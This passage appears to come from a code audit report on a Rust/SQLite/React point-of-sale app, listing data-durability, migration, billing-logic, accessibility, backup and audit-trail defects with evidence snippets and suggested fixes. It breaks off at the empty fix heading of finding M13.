> With journal_mode=WAL + synchronous=NORMAL, SQLite does NOT fsync the WAL at COMMIT. A COMMIT that returns SQLITE_OK — and therefore a sale that printed a bill, deducted stock and created an outstanding — is only in the OS page cache. Indian shop floors run on unprotected mains; a power cut takes every transaction committed since the last WAL fsync/checkpoint. The shop reopens with stock it has sold and bills it has printed but no sales rows, and customer outstanding (derived as total − paid_amount) silently drops for every lost bill. This is not a theoretical concern in this codebase: commands/auth/keystore.rs:140 sets `conn.execute_batch("PRAGMA synchronous = FULL;")?` and the regression test at commands/recovery.rs:686-687 documents why — "Catches: synchronous=NORMAL with implicit Drop-based close silently failing to fsync. Fixed by b79aa3a (synchronous=FULL + explicit close)." The lesson was applied to the 1-row keystore and not to the ledger.

**Evidence**

```
        // -- Performance / safety (AFTER schema, outside txn) ------------
        conn.execute_batch(
            "PRAGMA busy_timeout = 5000;\
              PRAGMA journal_mode = WAL;\
              PRAGMA foreign_keys = ON;\
              PRAGMA cache_size = -64000;\
              PRAGMA mmap_size = 268435456;\
              PRAGMA temp_store = MEMORY;\
              PRAGMA synchronous = NORMAL;\
              PRAGMA auto_vacuum = INCREMENTAL;\
              PRAGMA secure_delete = OFF;",
        )?;
```

**Suggested fix**

Set `PRAGMA synchronous = FULL` on the main DB connection (db/mod.rs:89). For a single-user POS the added fsync per commit is a few ms per bill — nothing next to losing a day's sales. If NORMAL is kept deliberately, it needs an ADR and a `wal_autocheckpoint` bound, neither of which exists.


### H44. Migration M-INLINE-020 issues PRAGMA foreign_keys = OFF inside an open BEGIN, where the codebase's own comment says it is a no-op, then drops an FK parent table

- **Where:** `src-tauri/src/db/mod.rs:746`
- **Dimension:** txn
- **Corroborated:** DUP-FKPRAGMA — txn + schema found the same pragma-in-transaction bug
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> SQLite documents `PRAGMA foreign_keys` as a no-op while a transaction is active, and db/mod.rs:1594 shows the team knows it (migration M039 deliberately sets the pragma BEFORE its SAVEPOINT for exactly this reason). M-INLINE-020 does the opposite: `BEGIN` at line 746, then the pragma at line 776's batch. FK enforcement is therefore still ON — earlier migrations M-INLINE-015 (db/mod.rs:556) and M-INLINE-018 (db/mod.rs:619) both end their batches with `PRAGMA foreign_keys = ON;` outside any transaction, so it is live by the time 020 runs. `sale_items` is an FK parent: `sale_return_lines.sale_item_id INTEGER NOT NULL REFERENCES sale_items(id) ON DELETE NO ACTION` (db/schema_final.sql:661). Concretely: an existing install carrying the `_schema_final_applied` marker but still holding legacy `sale_units.code='unit'` (the guard at db/mod.rs:736) that has ever recorded a sale return will hit `DROP TABLE IF EXISTS sale_items` with FK on, get SQLITE_CONSTRAINT, roll back, and `Db::open` returns Err — the shop's app will not unlock at all after the update, with no in-app path out.

**Evidence**

```
            if needs_unit_rename {
                conn.execute_batch("BEGIN")?;
                let res = (|| -> Result<(), rusqlite::Error> {
                    ...
                    conn.execute_batch(
                        "PRAGMA foreign_keys = OFF;\
                         CREATE TABLE sale_items_new (...);\
                         INSERT INTO sale_items_new SELECT ...;\
                         DROP TABLE IF EXISTS sale_items;\
                         ALTER TABLE sale_items_new RENAME TO sale_items;\
                         ...\
                         PRAGMA foreign_keys = ON;",
                    )?;

```

**Suggested fix**

Move `conn.execute_batch("PRAGMA foreign_keys = OFF;")` to before the `BEGIN` at db/mod.rs:746 and `PRAGMA foreign_keys = ON;` to after the COMMIT/ROLLBACK, mirroring migrate_text_timestamps_to_ms at db/mod.rs:1594-1597. The same pattern needs auditing in M-INLINE-015/018/026, which are correct today only because they happen to run outside a transaction.


### H45. Converting a quotation never marks it converted — the same quotation can be billed and stock-deducted repeatedly

- **Where:** `src-tauri/src/commands/sales/quotation.rs:106`
- **Dimension:** ux
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-QUOT — stock + txn + ux + state + arch all landed on convert_quotation

**Failure scenario**

> Cashier prints quotation QTN-0042 (₹8,400, 12 tins). Customer returns, cashier clicks "Convert to invoice" in the Recent bills panel. INV-0311 is created, 12 tins are deducted. `refreshRecent()` re-fetches; QTN-0042 comes back with status still `quotation`, so the badge still reads "Quotation" and the "Convert to invoice" link is still there. Ten minutes later another staff member (or the same cashier, who sees the quotation still sitting unconverted) clicks it again: INV-0312 is created for the same ₹8,400, another ₹8,400 cash payment row is written, and another 12 tins are deducted from `stock_balances`. Shop is now short 12 tins on paper and the day's cash total is ₹8,400 over. Nothing in the UI or the DB prevents an unbounded number of repeats.

**Evidence**

```
// convert_quotation inserts a NEW 'final' sale and deducts stock, but never
// touches the quotation row's status:
            let new_id: i64 = c.query_row(
                "INSERT INTO sales
                (no,customer_id,date,status,subtotal,bill_discount,total,
                 paid_amount,payment_modes_json,converted_from_id,user_id)
             VALUES (?1,?2,?3,'final',?4,?5,?6,?7,?8,?9,?10)
             RETURNING id",
...
                deduct_stock_for_line(c, StockLineRef { kind: kind.as_str(), item_id, formula_id, qty }, default_location, new_id, user_id)?;

// grep 'UPDATE sales' across src-tauri/src/commands/sales/*.rs returns only
// edit.rs:96 and return_sale.rs:405 — nothing in quotation.rs.
// There is also no UNIQUE constraint on converted_from_id (schema.sql:525).
```

**Suggested fix**

Inside the same transaction in `convert_quotation`, after inserting the final sale, mark the source quotation consumed — e.g. `UPDATE sales SET status = 'converted' WHERE id = ?1 AND status = 'quotation'` and abort with `SaleError::NotAQuotation` if `changes() == 0`. That single guard closes both the UI re-click and any concurrent double-invoke, and makes `saleStatus()`/the Convert button stop rendering for an already-converted quotation.


### H46. "Convert to invoice" hardcodes a full cash payment that was never tendered and force-acknowledges flagged customers

- **Where:** `src/pos/sales/SalesPage.tsx:286`
- **Dimension:** ux
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Customer pays for a ₹8,400 quotation half in cash and half by UPI, or asks to pay later. The cashier has no way to say so: one click on "Convert to invoice" writes `payment_modes: [{mode:"cash", amount: 8400_00}]` and `paid_amount = total`. At day close, `cash_sales_paise` is ₹8,400 higher than the drawer, producing a phantom short variance the owner cannot explain. Separately: the customer is flagged (`is_flagged = 1`) because of a prior bounced payment — the normal bill flow refuses to save until the cashier ticks the acknowledgement checkbox, but this path passes `acknowledge_flag: true` unconditionally, so the flag never reaches the cashier's eyes and the sale goes through. There is no confirmation dialog in front of either behaviour; the trigger is a plain text link one line under the sale row in the Recent bills list.

**Evidence**

```
  function handleConvert(sale: Sale) {
    if (sale.status !== "quotation") return;
    setBusy(true);
    convertQuotation({
      quotation_id: sale.id,
      paid_amount: sale.total,
      payment_modes: [{ mode: "cash", amount: sale.total }],
      acknowledge_flag: true,
    })

// Compare the guard the normal bill flow enforces, SalesPage.tsx:141-150:
//    !(isFlagged(customer) && !ackFlag) &&
// which requires the cashier to tick "I have verified the customer and wish to proceed."
// convert_quotation honours that flag server-side (quotation.rs:154-158):
```

**Suggested fix**

Route convert through the same payment UI the bill flow uses: open a confirm dialog that pre-fills the split at `sale.total` but lets the cashier choose modes/partial, and pass `acknowledge_flag` from an explicit checkbox that is only shown (and only defaults false) when the linked customer is flagged — never a literal `true`.


### H47. Esc while the Unsaved Changes modal is open wipes the cart instead of dismissing the modal

- **Where:** `src/components/ui/UnsavedChangesModal.tsx:52`
- **Dimension:** ux

**Failure scenario**

> Cashier has an 11-line bill built, total ₹14,200, customer selected, a card split half-entered. She clicks "Back to sales" by mistake. The Unsaved Changes modal appears (Cancel / Discard / Save as Draft). She presses Esc to back out — the universal gesture, and the one the page's own header advertises as "Esc Clear". Focus is on the Back button she just clicked, so `isTypingTarget` is false and the page-scope Esc handler fires: `clearDraft()` empties lines, customer, splits and bill discount. The modal is still open — nothing closed it — so the screen looks unchanged. She clicks Cancel, the modal closes, and the cart behind it is empty. Eleven lines re-keyed with the queue waiting. The same Esc hits `clearAll()` on ReturnPage (ReturnPage.tsx:348-356) and `draft.clearLines()` on InwardPage (InwardPage.tsx:256-263); F9 behind the modal likewise fires a real save.

**Evidence**

```
// UnsavedChangesModal is a hand-rolled portal that never registers with the
// modal-scope counter (no pushModalScope import or call anywhere in the file):
  return createPortal(
    <div
      role="dialog"
      aria-modal="true"
      aria-labelledby="unsaved-changes-title"

// src/lib/shortcuts.ts:50 — page-scope suppression depends entirely on that counter:
      if (def.scope !== "global" && isModalOpen()) return;

// so this stays live behind the modal (SalesPage.tsx:118-122):
  useFormShortcuts({
    onSubmit: () => handleSubmit({ preventDefault: () => {} } as FormEvent),
```

**Suggested fix**

Call `pushModalScope()` / `popModalScope()` in a `useEffect` gated on `open` inside UnsavedChangesModal, exactly as InlineDialog.tsx:85-89 does, and bind Escape in the modal to `onCancel`. Better still, rebuild UnsavedChangesModal on top of InlineDialog so it inherits scope, focus trap, focus restore and backdrop dismissal instead of re-implementing a modal that has none of them.


### H48. Returns accept fractional quantities of whole-unit items, corrupting stock balances for pcs SKUs

- **Where:** `src/pos/sales/ReturnPage.tsx:491`
- **Dimension:** ux

**Failure scenario**

> Customer returns tins from a 5-tin sale. The cashier clicks the QtyInput's up-arrow, which steps by 0.5 because `step={0.5}` is hardcoded regardless of unit. She lands on 2.5 and saves. Nothing rejects it: the frontend clamps only to [0, 5], and the backend checks only `qty > 0` and `2.5 + 0 <= 5`. A `sale_return_lines` row is written with `qty = 2.5`, a stock movement of +2.5 lands on a `pcs` item, and `stock_balances` for that SKU now holds a fractional count — 47.5 tins — that no physical count can ever reconcile and that every reorder-point and valuation report inherits. The refund is computed as `2.5 * 45000 = ₹1,125`, half a tin's money handed back. The sale path cannot produce this (clampQty rounds pcs to integers), so the ledger is only ever corrupted from the return side.

**Evidence**

```
                            <QtyInput
                              value={line.qty}
                              step={0.5}
                              onChange={(v) => updateLineQty(index, v)}
                            />

// updateLineQty clamps range only — no unit-aware rounding (ReturnPage.tsx:234-243):
  function updateLineQty(index: number, nextQty: number) {
    setLines((current) =>
      current.map((line, i) => {
        if (i !== index) return line;
        const maxQty = line.original_qty ?? 9999;
        return { ...line, qty: Math.min(Math.max(0, nextQty), maxQty) };
      }),
```

**Suggested fix**

Make ReturnPage unit-aware the same way the sale cart is: derive `step`/`min` from the line's unit (`isDecimalUnit(line.unit_code) ? 0.001 : 1`) and route `updateLineQty` through the shared `clampQty` from `useSaleDraft.ts` rather than a bare min/max. Back it with a server-side check in `return_sale.rs` that rejects a non-integer `qty` when the linked `sale_items.unit_type` is not `mtr`/`kg`, so the invariant holds whatever the caller does.


---

## Medium (69)

### M1. Every tinted status colour in the light theme is below 4.5:1 on its own tint — status badges and alerts fail AA

- **Where:** `src/components/ui/Badge.tsx:23`
- **Dimension:** a11y
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Computed from src/index.css light tokens (`--success: 142 71% 38%`, `--warning: 38 82% 38%`, `--destructive: 0 84.2% 60.2%`, `--info: 199 80% 40%`) composited over `--background: 0 0% 100%`: success #1CA64F on #E8F6ED = 2.86:1; danger #EF4444 on #FDECEC = 3.30:1; warning #B07611 on #F7F1E7 = 3.43:1; info #1484B8 on #E8F3F8 = 3.70:1. All are 12px `text-xs` normal text, which needs 4.5:1. StockStatusBadge (src/components/ui/StockStatusBadge.tsx:13,21,28) renders exactly these three variants on every row of the Items list, so the core stock signal — "Out of stock" / "Low · 3" / "12 in stock" — is the worst offender at 2.86:1 for in-stock. The same tokens fail as plain text: success on white is 3.18:1, destructive on white 3.76:1, and Alert's destructive variant on `--surface-risk: 0 84.2% 97%` is 3.41:1 (src/components/ui/Alert.tsx:13-19). Dark theme is mostly fine except destructive: #DC2828 on `--surface-risk: 0 62.8% 14%` is 3.52:1. WCAG 1.4.3, and a direct miss against PRODUCT.md's "Target WCAG AA contrast for all text and controls."

**Evidence**

```
        success:
          "border-success/30 bg-success/10 text-success",
        warning:
          "border-warning/30 bg-warning/10 text-warning",
        danger:
          "border-destructive/30 bg-destructive/10 text-destructive",
        muted:
          "border-transparent bg-muted text-muted-foreground",
        info: "border-info/30 bg-info/10 text-info",
```

**Suggested fix**

Darken the light-theme tokens until the tint pairs clear 4.5:1 — roughly `--success: 142 71% 27%`, `--warning: 38 82% 30%`, `--destructive: 0 74% 40%`, `--info: 199 80% 30%` — or stop using the same token for fill and text and add a `--*-text` token per status. Dark `--destructive` needs to move to about `0 84% 68%` to clear its surface-risk pairing.


### M2. Toast live region is mounted at the same moment as its first message, so the first toast is not announced

- **Where:** `src/components/ui/Toaster.tsx:75`
- **Dimension:** a11y

**Failure scenario**

> `if (!toasts.length) return null` means the `role="status"` element does not exist in the DOM until the instant its first child is inserted. Screen readers only announce mutations to live regions that were already present when the mutation happened; a region created with content in the same commit is typically silent (NVDA and JAWS both behave this way). Concrete: a cashier finalises a bill, the backend rejects it, `toast.error(...)` fires, the region and the "Payment failed" text mount together — the screen-reader user hears nothing and believes the sale committed. Two compounding problems in the same element: `aria-atomic="true"` on the *container* means every later toast re-reads the whole stack (a second toast re-announces the first), and `role="status"` is implicitly `aria-live="polite"`, so error toasts queue behind whatever is being read instead of interrupting. WCAG 4.1.3 Status Messages (Level AA).

**Evidence**

```
export function Toaster() {
  const toasts = useToasts();
  if (!toasts.length) return null;
  return createPortal(
    <div
      role="status"
      aria-atomic="true"
      className="fixed bottom-4 right-4 z-50 flex flex-col gap-2"
    >
```

**Suggested fix**

Always render the portal container (drop the early return; only the `toasts.map` output is conditional), move `aria-atomic="true"` off the container onto each ToastItem, and render a second always-present `role="alert"` region that error-variant toasts are portalled into.


### M3. Field never wires aria-describedby or aria-invalid; its error text is emitted inside the <label>, so it lands in the accessible name instead of the description

- **Where:** `src/components/ui/Field.tsx:16`
- **Dimension:** a11y

**Failure scenario**

> Field is used in 14 files and passed `error` in 18 places. Because the error/hint spans are inside the `<label>`, they become part of the control's accessible *name*, not its description, and the control is never marked `aria-invalid`. Two concrete outcomes. (a) Settings > Users: `<Field label="PIN" required error={errors.pin?.message}>` wrapping `<input {...register("pin")}/>` (src/lib/security/userManagement.tsx:174-186) — after a bad PIN, focusing the field announces "PIN PIN must be exactly 6 digits, edit" with no "invalid entry" state, and the required-ness is carried only by an `aria-hidden` asterisk with no `required`/`aria-required` on the input, so it is not programmatically determinable at all. (b) Worse where the caller adds its own `aria-label`: Settings > Shop, `<Field label="GSTIN" htmlFor="shop-gstin" error={gstinError} hint="Optional. Must be a valid 15-character GSTIN...">` wraps `<input id="shop-gstin" aria-label="GSTIN" ...>` (src/shell/routes/settings/ShopSettings.tsx:103-114). `aria-label` overrides the label text, so the hint and the error are now attached to the input by nothing at all — after the one-shot `role="alert"` announcement fires, a user who Tabs back to the field hears only "GSTIN, edit, invalid entry" and has no way to re-read why. WCAG 1.3.1 / 3.3.1.

**Evidence**

```
    <label className="block" htmlFor={htmlFor}>
      <span className="mb-1 block text-sm font-medium text-foreground">
        {label}
        {required && <span aria-hidden="true" className="text-destructive"> *</span>}
      </span>
      {children}
      {hint && !error && (
        <span className="mt-1 block text-xs text-muted-foreground">{hint}</span>
      )}
      {error && (
        <span role="alert" className="mt-1 block text-xs text-destructive">{error}</span>
      )}
    </label>
```

**Suggested fix**

Give Field a `useId()`, render the hint and error as siblings *after* `</label>` with `id={errorId}`/`id={hintId}`, and clone the child control with `aria-describedby={[hintId, errorId].filter(Boolean).join(' ')}`, `aria-invalid={error ? true : undefined}` and `aria-required={required || undefined}` (or accept those ids as a render-prop so callers wire them).


### M4. ActionMenu's arrow-key highlight is a background colour only — items never receive focus and the trigger has no aria-activedescendant

- **Where:** `src/components/ui/ActionMenu.tsx:174`
- **Dimension:** a11y

**Failure scenario**

> `openMenu()` never focuses the menu or any item, so DOM focus stays on the trigger button. The arrow keys are handled by a `window` keydown listener that only mutates `activeIndex`, whose sole effect is `enabledIndex === activeIndex && (action.danger ? "bg-destructive/10" : "bg-muted")` (line 286-289). The trigger carries `aria-haspopup="menu" aria-expanded={open}` (lines 237-238) but no `aria-controls` and no `aria-activedescendant`, and the `role="menuitem"` buttons have no `id`. Concrete: on Sales, a screen-reader user activates a row's "Actions" button. The menu opens, they press ArrowDown three times — the AT announces nothing because focus never left the trigger — then press Enter and "Delete" fires on the sale. The keyboard state machine is invisible to assistive tech. WCAG 4.1.2.

**Evidence**

```
      if (e.key === "ArrowDown") {
        e.preventDefault();
        setActiveIndex((i) => (i + 1) % enabledActions.length);
      }
      ...
      if (e.key === "Enter" && enabledActions[activeIndex]) {
        e.preventDefault();
        const action = enabledActions[activeIndex];
        action.onSelect?.();
```

**Suggested fix**

Give each menuitem `id={`${menuId}-${i}`}`, add `aria-controls={menuId}` and `aria-activedescendant={enabledActions[activeIndex] ? `${menuId}-${activeIndex}` : undefined}` to the trigger — or, simpler, call `.focus()` on the highlighted item in the arrow branches and let real focus carry the announcement.


### M5. MoneyInput reports a rejected amount only through a title tooltip and a red border — no announcement, no visible message

- **Where:** `src/components/ui/MoneyInput.tsx:100`
- **Dimension:** a11y

**Failure scenario**

> `commitValue()` on blur sets `invalid` and deliberately does NOT write the value through (line 59-62) — the amount the user typed is silently not committed. The only feedback is `aria-invalid`, a red border/text, and a `title` attribute. `title` is not surfaced on keyboard focus in any browser, is not exposed as a description by several screen readers when the element already has a name, and there is no visible text and no live region, so nothing is announced. Concrete: at the POS a cashier types "1,2OO" (letter O) into a discount/amount cell and Tabs away. The field snaps back to a red-bordered value, no message appears anywhere on screen, and a low-vision or screen-reader user gets no explanation of why the discount did not apply — they proceed and the bill totals wrong. Also violates PRODUCT.md's "Color must not be the only signal for status" and WCAG 3.3.1/3.3.3.

**Evidence**

```
        aria-invalid={invalid || undefined}
        title={invalid ? "Enter a valid amount" : undefined}
        className={cn(
          "min-h-10 w-full rounded border px-2 py-1.5 text-right text-sm tabular-nums outline-none transition-colors disabled:cursor-not-allowed",
          invalid && "border-destructive text-destructive focus:border-destructive focus:ring-destructive/20",
```

**Suggested fix**

Render a visible `<span id={errId} role="alert" className="text-xs text-destructive">Enter a valid amount</span>` when `invalid`, point `aria-describedby={invalid ? errId : undefined}` at it, and drop the `title`.


### M6. DatePicker's aria-current="date" marks the selected day rather than today, and today is signalled by background colour alone

- **Where:** `src/components/ui/DatePicker.tsx:218`
- **Dimension:** a11y

**Failure scenario**

> `aria-current="date"` conventionally means "this is today"; here it is put on the *selected* day and today gets no ARIA at all — today is conveyed purely by `bg-accent` (`--accent: 210 40% 96.1%` = #F1F5F9 over #FFFFFF popover, a 1.10:1 difference, with no change to the text). Concrete: an owner opens Reports > custom range via PeriodDropdown (src/components/ui/PeriodDropdown.tsx:79-81). A screen-reader user hears "17, current date" for the day they previously picked and hears nothing distinguishing today, so they pick the wrong `from` date and the report covers the wrong period; a low-vision user cannot see today at all because 1.10:1 is imperceptible. Each day button's accessible name is also the bare number ("17") with no month/year. WCAG 1.4.1 Use of Color and 4.1.2.

**Evidence**

```
              const isSelected = viewYear === year && viewMonth === month && d === selectedDay;
              const isToday = isCurrentMonth && d === today.getDate();
              return (
                <button
                  key={d}
                  type="button"
                  onClick={() => select(viewYear, viewMonth, d)}
                  aria-current={isSelected ? "date" : undefined}
                  className={cn(
                    "h-10 w-10 rounded text-sm transition-colors",
                    isSelected
                      ? "bg-primary text-primary-foreground font-medium"
                      : isToday
                        ? "bg-accent text-accent-foreground font-medium"
```

**Suggested fix**

Move `aria-current="date"` to `isToday`, express selection with `aria-pressed={isSelected}` (or wrap the grid in `role="grid"` and use `aria-selected`), give today a non-colour signal such as a ring or underline, and set `aria-label={`${d} ${MONTHS[viewMonth]} ${viewYear}`}` on each day button.


### M7. The hash-routing parser exists in two copies; the live one is private to App.tsx and untested, and the routing regression test exercises the dead copy and passes

- **Where:** `tests/frontend/routing.test.ts:7`
- **Dimension:** arch
- **Severity:** medium *(raised as high, corrected by impact review)*
- **Corroborated:** DUP-ROUTEDUP — routing + arch found the duplicated router

**Failure scenario**

> `src/shell/router.tsx:45` exports `readSalesSubRoute`; `src/App.tsx:178` defines a private, non-exported copy of the identical function and App.tsx uses only its own (`src/App.tsx:227` `useState(readSalesSubRoute)`). router.tsx is imported by exactly two files — `src/shell/hooks/useNavGuard.tsx:7` and `src/shell/hooks/useTabRouting.ts:8` — and those two hooks have zero consumers anywhere in `src/` or `tests/` (grep for `useTabRouting`/`useNavGuard` returns only their own definitions and useTabRouting's internal call). So the entire router.tsx + useNavGuard + useTabRouting subtree is unreachable at runtime. Change the `/^#\/sales\/return\/(.+)$/` regex in App.tsx:181 and sale-return deep links break in the shipped app while `pnpm exec vitest run tests/frontend/routing.test.ts` still reports "5 passed" (verified — it does). The leftover error string "not found in App.tsx" on line 9 is the fossil: the test was retargeted from App.tsx to router.tsx without anyone checking that router.tsx is dead.

**Evidence**

```
const app = readFileSync("src/shell/router.tsx", "utf8");
const fnStart = app.indexOf("function readSalesSubRoute");
if (fnStart < 0) throw new Error("readSalesSubRoute not found in App.tsx");
```

**Suggested fix**

Delete `src/shell/router.tsx`, `src/shell/hooks/useNavGuard.tsx` and `src/shell/hooks/useTabRouting.ts`, export `readSalesSubRoute`/`readTab` from App.tsx (or a new `src/routing.ts` that App.tsx imports), and repoint the test at the module the app actually runs — importing it, not reading it as text through `new Function`.


### M8. Multi-column label batches issue one printRaw call per strip, the exact spooler-flooding pattern the single-column path was rewritten to avoid

- **Where:** `src/barcodes/labelJobs.ts:172`
- **Dimension:** arch
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Queue 200 labels with the 2-up layout and print. `cols === 1` is false, so `chunkStrips(labels, 2)` yields 100 strips and `buildTsplJobs` returns 100 job payloads; useLabelBatch.ts:187 then awaits 100 separate `ipc.printRaw` calls into the Windows spooler. The function's own doc comment at lines 151-152 states that flooding the spooler is what produces blank labels — which is why the single-column branch (lines 162-171) collapses identical consecutive labels into one job with `PRINT qty`. The operator gets a partially blank 200-label run and has to reprint. Commit fe10cfa's message says this explicitly: "the multi-column path issues one call per strip, so a 200-label 2-up batch fires 100 of them. Same failure mode, live." It was knowingly left in. This is also the concrete answer to "which god-file caused a bug": fe10cfa took BulkLabelsPage from 1363 to 654 lines and on the way found `textOverflows` inlined twice, `fitArea` three times, a Spinner declared inside a render-body IIFE that remounted its input on every keystroke (multi-digit Font/Spacing/Margin values lost focus after one character), and a `filteredItems` memo whose deps `[items, query]` omitted the `brandMap` its body read, so brand-name search silently returned nothing.

**Evidence**

```
 * run-length encoded into `PRINT qty` so the spooler is not flooded (flooding
 * causes blank labels). Multi-column batches emit one job per strip.
...
  return chunkStrips(labels, cols).map((strip) =>
    buildTsplBytes(strip, widthMm, heightMm, cols, 1, config),
  );

// src/barcodes/useLabelBatch.ts:187
        for (const bytes of jobs) await ipc.printRaw(defaultPrinterName, bytes);
```

**Suggested fix**

Apply `runLengthEncode` per strip inside the `cols > 1` branch and emit one job, mirroring lines 162-171. `runLengthEncode` and `chunkStrips` are already exported and tested, so this is a few lines.


### M9. ts-rs is a declared dependency with zero uses, so there is no generated IPC type layer at all — every Rust↔TypeScript payload type is hand-written and unverified

- **Where:** `src-tauri/Cargo.toml:28`
- **Dimension:** arch
- **Severity:** medium *(raised as low, corrected by impact review)*

**Failure scenario**

> Grepping all of `src-tauri/` for `ts_rs`, `derive(TS)` or `export_to` returns nothing, and no `bindings/` directory exists anywhere in the repo. So ts-rs and its proc-macro tree (syn/quote) are compiled into every `cargo build` and `cargo check` for no output, and — more importantly — the premise that generated IPC types keep the two languages in sync is false: all ~200 command payload types are hand-transcribed into `src/domain/types.ts`, `src/pos/types.ts` and `src/lib/types.ts`. That is the mechanism behind the VendorOutstanding divergence above: nothing mechanical can catch a TS interface that promises a field the Rust struct does not serialize. The dependency's presence is actively misleading to an engineer looking for where the bindings come from.

**Evidence**

```
[dependencies]
ts-rs = "12.0.1"
# Tauri core
tauri = { version = "2", features = ["tray-icon", "test"] }
```

**Suggested fix**

Either remove the `ts-rs` line from Cargo.toml, or commit to it: add `#[derive(TS)] #[ts(export, export_to = "../src/domain/generated/")]` to the serialized command structs and delete the hand-written mirrors, starting with the ones that have already drifted.


### M10. Day-close backups never record their timestamp, so the backup gate reports "never backed up" forever

- **Where:** `src-tauri/src/commands/day_close.rs:779`
- **Dimension:** backup
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `do_backup` only writes the envelope; persisting the timestamp is a separate call, `record_backup` (src-tauri/src/commands/backup.rs:165-179), which writes `settings.last_backup_unix_ms`. `backup_now` calls it (commands/backup.rs:356) and the scheduler calls it (backup/scheduler.rs:158); the day-close path does not. `backup_gate_check` (src-tauri/src/commands/day_close.rs:311-330) reads exactly that column and returns `needs_prompt = true`, `reason = "never"` when it is NULL. Concretely: a shop that only ever backs up at day close does so every single evening for a year, and `cmd_backup_gate_check` still answers `reason: "never"` every evening, `backup_status.last_backup_unix_ms` stays `None`, and BackupPanel keeps showing the backup as overdue. Staff learn the warning is always on and stop reading it — and the app genuinely cannot tell whether a backup has ever succeeded.

**Evidence**

```
    // ponytail: do_backup first; does NOT touch state.db so safe before lock.
    if req.backup_decision == "back_up" {
        crate::commands::backup::do_backup(state.inner(), &app, None)
            .map_err(|e| AppError::Internal(format!("backup before day close failed: {e}")))?;
    }
```

**Suggested fix**

Call `crate::commands::backup::record_backup(state.inner(), metadata.created_at_unix_ms)` on the `do_backup` result in `cmd_trigger_day_close`, exactly as `backup_now` does.


### M11. Scheduled backups stop permanently after the first app restart, and the skip is completely silent

- **Where:** `src-tauri/src/backup/scheduler.rs:146`
- **Dimension:** backup
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `state.recovery_passphrase` is written in exactly two places: `first_launch_setup_at_path` (src-tauri/src/commands/recovery.rs:190) and the owner-only `set_recovery_passphrase` (recovery.rs:282). `unlock` does not set it, and the field defaults to `None` (src-tauri/src/commands/auth/types.rs:194). Concretely: shop is set up on Monday, automatic backups run that day. The PC is switched off that night. From Tuesday onward `passphrase_available` is false on every 15-minute tick, `decide` returns `SkipNoPassphrase`, and `tick` returns without logging anything at all — no warning, no event, no log line. The shop's only remaining backups are whatever someone remembers to trigger by hand, and the single signal is an `is_due` badge that (per the finding above) is stuck at overdue regardless. Six months later the disk fails and the newest envelope is from Monday of month one.

**Evidence**

```
    match decide(
        passphrase_available,
        cfg.last_backup_unix_ms,
        now,
        cfg.interval_hours,
    ) {
        Decision::SkipNoPassphrase | Decision::SkipNotDue => return,
        Decision::Run => {}
    }
```

**Suggested fix**

Either cache the recovery-derived backup key at unlock (the keystore already stores `rec_wrapped_dek`/`backup_salt`, so unlock can re-derive it) so the scheduler keeps working, or emit a warn-level log plus a distinct `BackupStatus` reason ("automatic backups paused — re-enter recovery phrase") so the silence becomes visible.


### M12. The `restore` command skips the integrity check its own module implements; `restore_envelope` is dead code

- **Where:** `src-tauri/src/commands/backup.rs:388`
- **Dimension:** backup

**Failure scenario**

> `src-tauri/src/backup/restore.rs::restore_envelope` exists precisely to do decrypt → `PRAGMA quick_check` → swap ("Quick integrity check before swapping into the live database", restore.rs:62-73), and it deletes the temp file and aborts if the check fails. Grepping the whole crate, `restore_envelope` has exactly one occurrence — its own definition at backup/restore.rs:36 — so it is never called. The live command decrypts and swaps with no page-level validation. `decrypt_and_verify` only proves the ciphertext matches its SHA-256 trailer and GCM tags; it says nothing about whether the SQLite pages inside were already corrupt when the snapshot was taken. Concretely: a backup taken from a database with a bad page encrypts and verifies perfectly, "Test recover" is never clicked (it is optional in RestoreDialog), and `restore` swaps the corrupt database over a live one that was fine — the only copy of the good data now living in the single-slot `.prev` that the next restore deletes.

**Evidence**

```
    with_restore_keys(state.inner(), "restore", |key| {
        decrypt_and_verify(&canonical, key, &temp_path)
    })?;

    atomic_swap(&live_db, &temp_path).map_err(err_str)?;
```

**Suggested fix**

Have the `restore` command call `restore::restore_envelope` (adding the key-candidate loop to it) instead of hand-rolling decrypt + swap, or inline the same `quick_check` gate before `atomic_swap`.


### M13. Owner day-close reopen hard-deletes the closed-day row and writes no audit record; the day_close_audit table is created but never written to anywhere

- **Where:** `src-tauri/src/commands/day_close.rs:410`
- **Dimension:** errors
- **Severity:** medium *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-REOPEN — money + errors + time all flagged day-reopen losing the audit row

**Failure scenario**

> Monday's day-close is submitted: opening_cash 5,000.00, counted cash 41,250.00, variance -320.00. Tuesday the owner clicks "reopen day" for Monday. `cmd_admin_reopen_day` runs `DELETE FROM day_close WHERE id = ?1`. The row — opening_cash_paise, cash/card/upi_sales_paise, expenses_paise, closing_cash_paise, counted cash, the variance, and the user_id who closed it — is gone. `grep -rn "day_close_audit" src-tauri/src` returns only the three CREATE-TABLE lines in db/mod.rs; there is no INSERT anywhere in 45k LOC, and `admin_reopen` calls neither `obs::audit_event` nor any `log::` macro. Because the audit table is declared `ON DELETE CASCADE` on day_close_id, even a future audit row would be deleted by this same statement. Two weeks later the owner phones: "Monday shows as never closed and the ₹320 short is gone — who did that?" There is no answer available: no row, no audit entry, no log line (the release log level is Warn and nothing here logs at any level). This directly violates the stated invariant "Day close locks a day. Reopen is owner-only and audited" — it is owner-only but entirely unaudited, and it is a delete rather than a reopen.

**Evidence**

```
/// Owner-override delete of a day_close row (E52: owner can re-open a day).
pub fn admin_reopen(db: &Db, id: i64) -> Result<bool, DayCloseError> {
    db.with_conn(|c| -> Result<bool, DayCloseError> {
        let n = c.execute("DELETE FROM day_close WHERE id = ?1", params![id])?;
        Ok(n > 0)
    })
}

// caller, day_close.rs:926-933:
pub fn cmd_admin_reopen_day(state: tauri::State<'_, AppState>, id: i64) -> AppResult<bool> {
    ipc_auth::authorize_err("cmd_admin_reopen_day", state.inner())?;
    ...
    Ok(admin_reopen(db, id)?)
}
```

**Suggested fix**

